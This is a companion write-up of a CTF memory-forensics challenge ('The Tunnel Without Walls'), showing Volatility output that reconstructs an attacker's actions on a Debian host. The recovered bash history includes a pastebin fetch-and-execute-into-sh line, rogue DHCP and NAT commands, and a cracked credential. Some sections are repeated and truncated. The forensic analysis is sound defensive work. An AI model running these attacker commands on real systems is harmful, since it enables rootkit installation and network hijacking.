# The Tunnel Without Walls

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F565B98DA4E0073C`
> Repository: CleanCoderK/Holmes_CTF_2025_HTB
> Original path: 05_The_Tunnel_Without_Walls.md
> Source: https://github.com/CleanCoderK/Holmes_CTF_2025_HTB/blob/f8d8b623a8196e71e60ec1bce02cc42c59877a94/05_The_Tunnel_Without_Walls.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Holmes CTF 2025 HTB
**Difficulty:** 

## Description

Q01) What is the Linux kernel version of the provided image? (string) Now we have linux memory forensic image. Let's try to use vol3 banners plugin to check the profile.

## Concept

Q01) What is the Linux kernel version of the provided image? (string) Now we have linux memory forensic image. Let's try to use vol3 banners plugin to check the profile.

## Objective

Reproduce the documented solution for The Tunnel Without Walls and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Q01
- Q02
- Q02 (command 2)
- Q03

## Tools

wget, strings, file, volatility, hashcat, docker

## Phases

### analysis: Q01

Q01) What is the Linux kernel version of the provided image? (string) Now we have linux memory forensic image. Let's try to use vol3 banners plugin to check the profile.

```bash
➜  vol3 -f memdump.mem banners
Volatility 3 Framework 2.18.1
Progress:  100.00		PDB scanning finished
Offset	Banner

0x67200200	Linux version 5.10.0-35-amd64 (debian-kernel@lists.debian.org) (gcc-10 (Debian 10.2.1-6) 10.2.1 20210110, GNU ld (GNU Binutils for Debian) 2.35.2) #1 SMP Debian 5.10.237-1 (2025-05-19)
0x7f40ba40	Linux version 5.10.0-35-amd64 (debian-kernel@lists.debian.org) (gcc-10 (Debian 10.2.1-6) 10.2.1 20210110, GNU ld (GNU Binutils for Debian) 2.35.2) #1 SMP Debian 5.10.237-1 (2025-05-19)
0x94358280	Linux version 5.10.0-35-amd64 (debian-kernel@lists.debian.org) (gcc-10 (Debian 10.2.1-6) 10.2.1 20210110, GNU ld (GNU Binutils for Debian) 2.35.2) #1 SMP Debian 5.10.237-1 (2025-05-19)
0xa9fc5ac0	Linux version 5.10.0-35-amd64 (debian-kernel@lists.debian.org) (gcc-10 (Debian 10.2.1-6) 10.2.1 20210110, GNU ld (GNU Binutils for Debian) 2.35.2) #1 SMP Debian 5.10.237-1 (2025-05-19)
0x12ee9c300	Linux version 5.10.0-35-amd64 (debian-kernel@lists.debian.org) (gcc-10 (Debian 10.2.1-6) 10.2.1 20210110, GNU ld (GNU Binutils for Debian) 2.35.2) #1 SMP Debian 5.10.237-1 (2025-05-19)
```

### analysis: Q02

Q02) The attacker connected over SSH and executed initial reconnaissance commands. What is the PID of the shell they used? (number) Our team decided to use Volatility 2 because it contains useful plugins, but we need the proper Linux profile. We found it from this link. Download the profile and place it into the "/volatility/plugins/overlays/linux" directory. After downloading the Linux profile, we verify that it is placed in the correct directory: Next, we check if Volatility 2 can recognize th

```bash
➜  vol2 --info | grep -i linux | head
Volatility Foundation Volatility Framework 2.6.1
LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 - A Profile for Linux Debian_5.10.0-35-amd64_5.10.237-1_amd64 x64
LinuxAMD64PagedMemory          - Linux-specific AMD 64-bit address space.
linux_apihooks             - Checks for userland apihooks
linux_arp                  - Print the ARP table
linux_aslr_shift           - Automatically detect the Linux ASLR shift
linux_banner               - Prints the Linux banner information
linux_bash                 - Recover bash history from bash process memory
linux_bash_env             - Recover a process' dynamic environment variables
linux_bash_hash            - Recover bash hash table from bash process memory
linux_check_afinfo         - Verifies the operation function pointers of network protocols
```

**Expected:** ➜  ls volatility/plugins/overlays/linux
Debian_5.10.0-35-amd64_5.10.237-1_amd64.zip
...
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_pstree
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
Name                 Pid             Uid
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
systemd              1
.systemd-journal     232
.systemd-udevd       254
.systemd-timesyn     289             104
.VGAuthService       295
.vmtoolsd            296
.cron                350
.dbus-daemon         351             103
.rsyslogd            354
.systemd-logind      355
.agetty              558
.containerd          559
.sshd                560
..sshd               13585
...sshd              13607           1000
....bash             13608           1000
.....su              20703           1000
......bash           22714
..sshd               63454
...sshd              63460           1000
....bash             63461           1000
..

### analysis: Q02 (command 2)

Q02) The attacker connected over SSH and executed initial reconnaissance commands. What is the PID of the shell they used? (number) Our team decided to use Volatility 2 because it contains useful plugins, but we need the proper Linux profile. We found it from this link. Download the profile and place it into the "/volatility/plugins/overlays/linux" directory. After downloading the Linux profile, we verify that it is placed in the correct directory: Next, we check if Volatility 2 can recognize th

```bash
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_bash
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
Pid      Name                 Command Time                   Command
-------- -------------------- ------------------------------ -------
   13608 bash                 2025-09-03 08:16:48 UTC+0000   id
   13608 bash                 2025-09-03 08:16:52 UTC+0000
   13608 bash                 2025-09-03 08:16:52 UTC+0000   cat /etc/os-release
   13608 bash                 2025-09-03 08:16:58 UTC+0000   uname -a
   13608 bash                 2025-09-03 08:17:02 UTC+0000   ip a
   13608 bash                 2025-09-03 08:17:04 UTC+0000   0
   13608 bash                 2025-09-03 08:17:04 UTC+0000   ps aux
   13608 bash                 2025-09-03 08:17:25 UTC+0000   docker run -v /etc/:/mnt -it alpine
   13608 bash                 2025-09-03 08:18:11 UTC+0000   su jm
   22714 bash                 2025-09-03 08:18:15 UTC+0000   poweroff
   22714 bash                 2025-09-03 08:18:31 UTC+0000   id
   22714 bash                 2025-09-03 08:18:40 UTC+0000   wget -q -O- https://pastebin.com/raw/hPEBtinX|sh
   22714 bash                 2025-09-03 08:19:48 UTC+0000   nano /etc/sysctl.conf
   22714 bash                 2025-09-03 08:20:04 UTC+0000   sysctl --system
   22714 bash                 2025-09-03 08:20:15 UTC+0000   iptables -A FORWARD -i ens192 -o ens224 -m state --state ESTABLISHED,RELATED -j ACCEPT
   22714 bash                 2025-09-03 08:20:15 UTC+0000   iptables -A FORWARD -i ens224 -o ens192 -j ACCEPT
   22714 bash                 2025-09-03 08:20:16 UTC+0000   iptables -t nat -A POSTROUTING -s {target_ip}/24 -o ens192 -j MASQUERADE
   22714 bash                 2025-09-03 08:20:31 UTC+0000   apt install -y dnsmasq
   22714 bash                 2025-09-03 08:20:50 UTC+0000   rm /etc/dnsmasq.conf
   22714 bash                 2025-09-03 08:20:56 UTC+0000   nano /etc/dnsmasq.conf
   22714 bash                 2025-09-03 08:21:23 UTC+0000   systemctl enable --now dnsmasq
   22714 bash                 2025-09-03 08:21:30 UTC+0000   systemctl restart dnsmasq
   22714 bash                 2025-09-03 08:21:38 UTC+0000   cd /tmp/
   22714 bash                 2025-09-03 08:21:42 UTC+0000   ????????????????????????????????0
   22714 bash                 2025-09-03 08:21:42 UTC+0000   nano default.conf
   22714 bash                 2025-09-03 08:21:42 UTC+0000   ????????????????????????????????0
   22714 bash                 2025-09-03 08:21:42 UTC+0000   ????????????????????????????????0
   22714 bash                 2025-09-03 08:21:42 UTC+0000   ????????????????????????????????0
   22714 bash                 2025-09-03 08:22:03 UTC+0000   docker run -d --name jm_proxy --network host -v $(pwd)/default.conf:/etc/nginx/conf.d/default.conf:r
```

**Expected:** ➜  ls volatility/plugins/overlays/linux
Debian_5.10.0-35-amd64_5.10.237-1_amd64.zip
...
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_pstree
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
Name                 Pid             Uid
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
systemd              1
.systemd-journal     232
.systemd-udevd       254
.systemd-timesyn     289             104
.VGAuthService       295
.vmtoolsd            296
.cron                350
.dbus-daemon         351             103
.rsyslogd            354
.systemd-logind      355
.agetty              558
.containerd          559
.sshd                560
..sshd               13585
...sshd              13607           1000
....bash             13608           1000
.....su              20703           1000
......bash           22714
..sshd               63454
...sshd              63460           1000
....bash             63461           1000
..

### analysis: Q03

Q03) After the initial information gathering, the attacker authenticated as a different user to escalate privileges. Identify and submit that user's credentials. (user:password) We observed that the attacker authenticated as the jm user in the bash history. We tried to dump "/etc/passwd" and "/etc/shadow" to crack the user password hashes. Using the "linux_find_file" plugin with the "-F" option, we tried to find the inode and then used the "-i" option to dump the cached file contents from memory

```bash
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_find_file -F "/etc/passwd"
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
Inode Number                  Inode File Path
---------------- ------------------ ---------
         1832456 0xffff9b33ac0378c0 /etc/passwd
```

**Expected:** 13608 bash                 2025-09-03 08:18:11 UTC+0000   su jm
...
➜  cat passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/sys

### analysis: Q03 (command 2)

Q03) After the initial information gathering, the attacker authenticated as a different user to escalate privileges. Identify and submit that user's credentials. (user:password) We observed that the attacker authenticated as the jm user in the bash history. We tried to dump "/etc/passwd" and "/etc/shadow" to crack the user password hashes. Using the "linux_find_file" plugin with the "-F" option, we tried to find the inode and then used the "-i" option to dump the cached file contents from memory

```bash
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_find_file -i 0xffff9b33ac0378c0 -O passwd
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
```

**Expected:** 13608 bash                 2025-09-03 08:18:11 UTC+0000   su jm
...
➜  cat passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/sys

### analysis: Q03 (command 3)

Q03) After the initial information gathering, the attacker authenticated as a different user to escalate privileges. Identify and submit that user's credentials. (user:password) We observed that the attacker authenticated as the jm user in the bash history. We tried to dump "/etc/passwd" and "/etc/shadow" to crack the user password hashes. Using the "linux_find_file" plugin with the "-F" option, we tried to find the inode and then used the "-i" option to dump the cached file contents from memory

```bash
➜  cat hash.txt
$1$jm$poAH2RyJp8ZllyUvIkxxd0

➜  hashcat -m 500 -a 0 hash.txt /usr/share/wordlists/rockyou.txt

➜  hashcat -m 500 --show hash.txt
$1$jm$poAH2RyJp8ZllyUvIkxxd0:WATSON0
```

**Expected:** 13608 bash                 2025-09-03 08:18:11 UTC+0000   su jm
...
➜  cat passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/sys

### analysis: Q04

Q04) The attacker downloaded and executed code from Pastebin to install a rootkit. What is the full path of the malicious file? (/path/filename.ext) We tried to find rootkits that break themselves from the module list but not from sysfs using the "linux_check_modules" plugin. We found a suspicious module named "Nullincrevenge". Next, we used "linux_enumerate_files" to list files referenced by the filesystem cache and redirected the output to a file named linux_enumerate_files. We then searched f

Documented artifact:
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_check_modules
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
    Module Address       Core Address       Init Address Module Name
------------------ ------------------ ------------------ ------------------------
0xffffffffc06dab40 0xffffffffc06d4000                0x0 vmw_vsock_v...ort_common
0xffffffffc0aa0040 0xffffffffc0a9e000                0x0 Nullincrevenge

**Expected:** output to a file named linux_enumerate_files.

### analysis: Q04 (command 2)

Q04) The attacker downloaded and executed code from Pastebin to install a rootkit. What is the full path of the malicious file? (/path/filename.ext) We tried to find rootkits that break themselves from the module list but not from sysfs using the "linux_check_modules" plugin. We found a suspicious module named "Nullincrevenge". Next, we used "linux_enumerate_files" to list files referenced by the filesystem cache and redirected the output to a file named linux_enumerate_files. We then searched f

Documented artifact:
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_enumerate_files > linux_enumerate_files

➜  cat linux_enumerate_files| grep -i 'Nullincrevenge'
0xffff9b3386454a80                    298762 /usr/lib/modules/5.10.0-35-amd64/kernel/lib/Nullincrevenge.ko

**Expected:** output to a file named linux_enumerate_files.

### analysis: Q05

Q05) What is the email account of the alleged author of the malicious file? (user@example.com) We dumped the previously identified suspicious file and checked its author.

Documented artifact:
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_find_file -F "/usr/lib/modules/5.10.0-35-amd64/kernel/lib/Nullincrevenge.ko"
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
Inode Number                  Inode File Path
---------------- ------------------ ---------
          298762 0xffff9b3386454a80 /usr/lib/modules/5.10.0-35-amd64/kernel/lib/Nullincrevenge.ko

➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_find_file -i 0xffff9b3386454a80 -O Nullincrevenge.ko
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes

➜  strings Nullincrevenge.ko | grep -i author
author=i-am-the@network.now
__UNIQUE_ID_author610

### analysis: Q06

Q06) The next step in the attack involved issuing commands to modify the network settings and installing a new package. What is the name and PID of the package? (package name,PID) From the bash history, we observed that the attacker was installing a new package called dnsmasq. We then checked the process tree using linux_pstree to get the PID of the dnsmasq process:

Documented artifact:
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_bash | grep -i 'install'
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
   22714 bash                 2025-09-03 08:20:31 UTC+0000   apt install -y dnsmasq

### analysis: Q06 (command 2)

Q06) The next step in the attack involved issuing commands to modify the network settings and installing a new package. What is the name and PID of the package? (package name,PID) From the bash history, we observed that the attacker was installing a new package called dnsmasq. We then checked the process tree using linux_pstree to get the PID of the dnsmasq process:

Documented artifact:
➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_pstree | grep -i 'dnsmasq'
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
.dnsmasq             38687           106

### analysis: Q07

Q07) Clearly, the attacker's goal is to impersonate the entire network. One workstation was already tricked and got its new malicious network configuration. What is the workstation's hostname? Time for some external research. We searched for dnsmasq related to the hostname and found two interesting files: dnsmasq.conf and dnsmasq.leases. We then dumped and analyzed these files and were able to identify the hostname from dnsmasq.leases file. Dumping dnsmasq.leases file:

Documented artifact:
➜  cat linux_enumerate_files| grep -i 'dnsmasq.leases'
0xffff9b33ac25b8c0                   1053842 /var/lib/misc/dnsmasq.leases

➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_find_file -F "/var/lib/misc/dnsmasq.leases"
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
Inode Number                  Inode File Path
---------------- ------------------ ---------
         1053842 0xffff9b33ac25b8c0 /var/lib/misc/dnsmasq.leases

➜  vol2 -f memdump.mem --profile=LinuxDebian_5_10_0-35-amd64_5_10_237-1_amd64x64 linux_find_file -i 0xffff9b33ac25b8c0 -O dnsmasq.leases
Volatility Foundation Volatility Framework 2.6.1
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes
WARNING : volatility.debug    : Overlay structure cpuinfo_x86 not present in vtypes

➜  cat dnsmas

## Source

- Repository: `CleanCoderK/Holmes_CTF_2025_HTB`
- Path: `05_The_Tunnel_Without_Walls.md`
- Commit: `f8d8b623a8196e71e60ec1bce02cc42c59877a94`
- URL: https://github.com/CleanCoderK/Holmes_CTF_2025_HTB/blob/f8d8b623a8196e71e60ec1bce02cc42c59877a94/05_The_Tunnel_Without_Walls.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
